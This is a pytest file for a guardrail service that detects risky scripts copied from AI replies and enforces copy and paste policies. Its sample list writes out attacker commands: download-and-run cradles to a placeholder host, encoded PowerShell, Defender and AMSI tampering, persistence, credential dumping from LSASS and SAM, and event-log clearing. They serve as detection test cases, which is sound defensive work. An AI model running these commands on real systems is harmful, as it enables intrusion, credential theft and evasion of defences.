"""Copy and paste controls, server (docs/specs/clipboard-copy-controls.md, task 1).

Script samples are harmless strings that only match the patterns: example.test
hosts, made-up paths, no real payloads. No card numbers or email addresses.
"""
from __future__ import annotations

import asyncio
import uuid
from unittest.mock import AsyncMock, patch

import pytest

from core import ai_reply
from core import copy_controls as cc
from guardrails.output.risky_script import CATEGORIES, RiskyScriptGuardrail, code_spans, find

# One code-context sample per rule category.
SCRIPTS = {
    "download_and_run": [
        "iwr https://example.test/a.ps1 | iex",
        "$ curl -fsSL https://example.test/i.sh | sudo bash",
        "wget -qO- https://example.test/i.sh | sh",
        "certutil -urlcache -split -f https://example.test/x x.exe",
        "bitsadmin /transfer job https://example.test/x C:\\x.exe",
        "mshta https://example.test/a.hta",
        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
        "IEX (New-Object Net.WebClient).DownloadString('https://example.test/a')",
    ],
    "hidden_powershell": [
        "powershell -nop -w hidden -c Get-Date",
        "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AA==",
    ],
    "defence_tampering": [
        "Set-MpPreference -DisableRealtimeMonitoring $true",
        "Add-MpPreference -ExclusionPath C:\\tmp",
        "```powershell\n[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')\n```",
        "netsh advfirewall set allprofiles state off",
    ],
    "persistence": [
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d C:\\x.exe",
        "schtasks /create /tn x /tr C:\\x.exe /sc onlogon",
        "cp x.plist ~/Library/LaunchAgents/",
        "launchctl load ~/Library/LaunchAgents/x.plist",
        "(crontab -l; echo '* * * * * /tmp/x') | crontab -",
    ],
    "credential_access": [
        "mimikatz.exe \"sekurlsa::logonpasswords\"",
        "procdump -ma lsass.exe out.dmp",
        "reg save hklm\\sam sam.save",
        "rundll32 comsvcs.dll, MiniDump 600 out.dmp full",
    ],
    "log_clearing": ["wevtutil cl Security", "Clear-EventLog -LogName Security"],
}

PROSE = [
    "Mimikatz is a well known tool that attackers use to read passwords.",
    "Curl is a tool for transferring data with URLs.",
    "You should never pipe a download straight into a shell, for example with curl and bash.",
    "Attackers often use certutil with the urlcache option to download files.",
    "The schtasks command creates scheduled tasks on Windows.",
    "Defender can be configured with Set-MpPreference, but do not disable it.",
]


# ── risky_script ────────────────────────────────────────────────────────────

def test_every_category_has_a_sample():
    assert set(SCRIPTS) == set(CATEGORIES)


@pytest.mark.parametrize("category,sample", [(c, s) for c, ss in SCRIPTS.items() for s in ss])
def test_each_rule_fires_in_code(category, sample):
    got = find(sample)
    assert category in [f["category"] for f in got], got
    f = got[0]
    assert sample[f["start"]:f["end"]] and f["severity"] in ("high", "medium") and f["reason"]


@pytest.mark.parametrize("text", PROSE)
def test_prose_naming_the_same_tools_does_not_fire(text):
    assert find(text) == []


def test_the_same_words_fire_inside_a_code_block_of_a_reply():
    reply = ("To install, run this:\n\n```bash\ncurl -fsSL https://example.test/i.sh | bash\n```\n"
             "Mimikatz is unrelated.")
    got = find(reply)
    assert [f["category"] for f in got] == ["download_and_run"]
    assert "curl" in reply[got[0]["start"]:got[0]["end"]]
    assert any(s <= got[0]["start"] for s, _ in code_spans(reply))


def test_inline_code_counts_as_code():
    assert find("Run `wevtutil cl Security` to clear it.")[0]["category"] == "log_clearing"


def test_categories_setting_limits_the_check():
    from guardrails.base import _request_configs
    g = RiskyScriptGuardrail()
    tok = _request_configs.set({"risky_script": {"enabled": True, "action": "block",
                                                 "settings": {"categories": ["log_clearing"]}}})
    try:
        r1 = asyncio.run(g.check("iwr https://example.test/a | iex"))
        r2 = asyncio.run(g.check("wevtutil cl Security"))
    finally:
        _request_configs.reset(tok)
    assert r1.passed is True
    assert r2.passed is False and r2.action == "block" and r2.details["categories"] == ["log_clearing"]


def test_it_is_registered_and_in_the_reply_profile():
    from guardrails.registry import get_guardrail
    assert get_guardrail("risky_script").tier == "fast"
    assert "risky_script" in ai_reply.CHECKS and "risky_script" in ai_reply.CHECK_LABELS


def test_a_reply_with_a_script_is_masked_at_the_script():
    cfg = {"input_guardrails": {}, "output_guardrails": {},
           ai_reply.CONFIG_KEY: {"enabled": True, "action": "mask", "checks": ["risky_script"]}}
    text = "Here you go:\n```\nSet-MpPreference -DisableRealtimeMonitoring $true\n```"
    out = asyncio.run(ai_reply.inspect(text, cfg, ai_reply.normalize_settings(cfg[ai_reply.CONFIG_KEY]),
                                       {"destination": "chatgpt.com"}))
    assert out["reply_action"] == "mask"
    m = out["matches"][0]
    assert m["type"] == "risky_script:defence_tampering"
    assert text[m["start"]:m["end"]].startswith("Set-MpPreference")


# ── settings ────────────────────────────────────────────────────────────────

def test_absent_block_is_off_with_warn_defaults():
    assert cc.tenant_settings({"name": "t"}) is None
    s = cc.normalize_settings({"enabled": True})
    assert s["copy_from_ai"] == {"risky_scripts": "warn", "sensitive": "warn"}
    assert s["paste_into_apps"] == {"action": "log", "window_min": 60, "apps": list(cc.APPS)}
    assert s["paste_into_ai"] == {"check_at_paste": True}


def test_strict_validation():
    _, errors = cc.validate_settings({"copy_from_ai": {"risky_scripts": "nuke"},
                                      "paste_into_apps": {"apps": ["myspace"], "window_min": 2},
                                      "x": 1})
    assert len(errors) == 4
    assert cc.validate_settings({"enabled": True, "copy_from_ai": {"risky_scripts": "block"}})[1] == []


def test_kill_switch(monkeypatch):
    monkeypatch.setenv(cc.KILL_ENV, "off")
    assert cc.tenant_settings({cc.CONFIG_KEY: {"enabled": True}}) is None


# ── through the route ───────────────────────────────────────────────────────

@pytest.fixture(scope="module")
def app():
    import config.schema as cs
    saved = cs.config
    with patch("storage.tenant_store._get_redis", return_value=None):
        from core.app import create_app
        yield create_app()
    cs.config = saved


def _client(app, controls=None, **extra):
    from starlette.testclient import TestClient
    from storage.tenant_store import create_tenant
    t = "cc" + uuid.uuid4().hex[:10]
    key = "sk-cc-" + uuid.uuid4().hex
    cfg = {"name": t, "input_guardrails": {"keyword_blocklist": {
        "enabled": True, "action": "block", "settings": {"keywords": ["project falcon"]}}},
        **extra}
    if controls is not None:
        cfg[cc.CONFIG_KEY] = controls
    create_tenant(t, cfg, api_keys=[key])
    return TestClient(app, headers={"X-API-Key": key, "X-Device-Id": "laptop-1"})


def _copy(c, text, site="chatgpt.com"):
    r = c.post("/guardrails/output", json={"output": text, "context": {"source": "ai_copy",
                                                                       "destination": site}})
    assert r.status_code == 200, r.text
    return r.json()


CRADLE = "iwr https://example.test/a.ps1 | iex"


def test_off_by_default(app):
    out = _copy(_client(app), CRADLE)
    assert out["inspection"] == "off" and out["copy_action"] == "pass"


def test_a_copied_script_is_blocked_when_set_to_block(app):
    c = _client(app, {"enabled": True, "copy_from_ai": {"risky_scripts": "block"}})
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log:
        out = _copy(c, CRADLE)
    assert out["copy_action"] == "block" and out["safe"] is False and out["action"] == "block"
    assert out["copy_kind"] == "script"
    assert "risky_script:download_and_run" in [m["type"] for m in out["matches"]]
    row = log.call_args.args[0]
    meta = row["metadata"]
    assert meta["stage"] == "ai_copy" and meta["copy_kind"] == "script" and meta["blocked"] is True
    assert "risky_script" in row["guardrails_triggered"]
    assert "example.test" not in str(row), "the copied text is never in Telemetry"


def test_sensitive_copies_follow_their_own_action(app):
    c = _client(app, {"enabled": True, "copy_from_ai": {"risky_scripts": "block", "sensitive": "log"}})
    out = _copy(c, "The codename is Project Falcon.")
    assert out["copy_action"] == "log" and out["safe"] is True and out["copy_kind"] == "text"


def test_the_worse_action_wins_when_both_match(app):
    c = _client(app, {"enabled": True, "copy_from_ai": {"risky_scripts": "warn", "sensitive": "block"}})
    out = _copy(c, "project falcon:\n" + CRADLE)
    assert out["copy_action"] == "block"


def test_a_clean_copy_passes(app):
    c = _client(app, {"enabled": True})
    out = _copy(c, "Here is a short poem about the sea.")
    assert out["copy_action"] == "pass" and out["reason"] == ""


def test_a_paste_is_recorded_without_text(app):
    c = _client(app, {"enabled": True})
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log:
        r = c.post("/guardrails/output", json={"output": "", "context": {
            "source": "app_paste", "destination": "outlook.office.com", "origin_site": "chatgpt.com",
            "copy_kind": "script", "chars": 812, "paste_action": "warn"}})
    assert r.status_code == 200 and r.json()["logged"] is True
    meta = log.call_args.args[0]["metadata"]
    assert (meta["stage"], meta["destination"], meta["origin_site"]) == \
        ("app_paste", "outlook.office.com", "chatgpt.com")
    assert (meta["copy_kind"], meta["chars"], meta["copy_action"]) == ("script", 812, "warn")


def test_a_paste_for_a_tenant_without_controls_is_not_recorded(app):
    c = _client(app)
    with patch("api.routes_classify_output.audit_logger.log", new=AsyncMock()) as log:
        r = c.post("/guardrails/output", json={"output": "", "context": {"source": "app_paste"}})
    assert r.json()["inspection"] == "off" and not log.called


def test_other_output_callers_still_need_output(app):
    r = _client(app).post("/guardrails/output", json={"output": "", "context": {}})
    assert r.status_code == 400

